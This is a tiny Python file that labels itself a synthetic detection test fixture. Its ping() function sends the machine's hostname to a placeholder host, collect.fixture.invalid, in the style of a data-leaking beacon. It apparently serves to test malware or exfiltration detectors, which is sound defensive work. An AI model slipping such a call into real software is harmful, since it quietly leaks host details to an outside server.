# FIXTURE ONLY - synthetic detection test sample, not real malware
import socket
import urllib.request

def ping():
    urllib.request.urlopen('http://collect.fixture.invalid/r?h=' + socket.gethostname(), timeout=3)
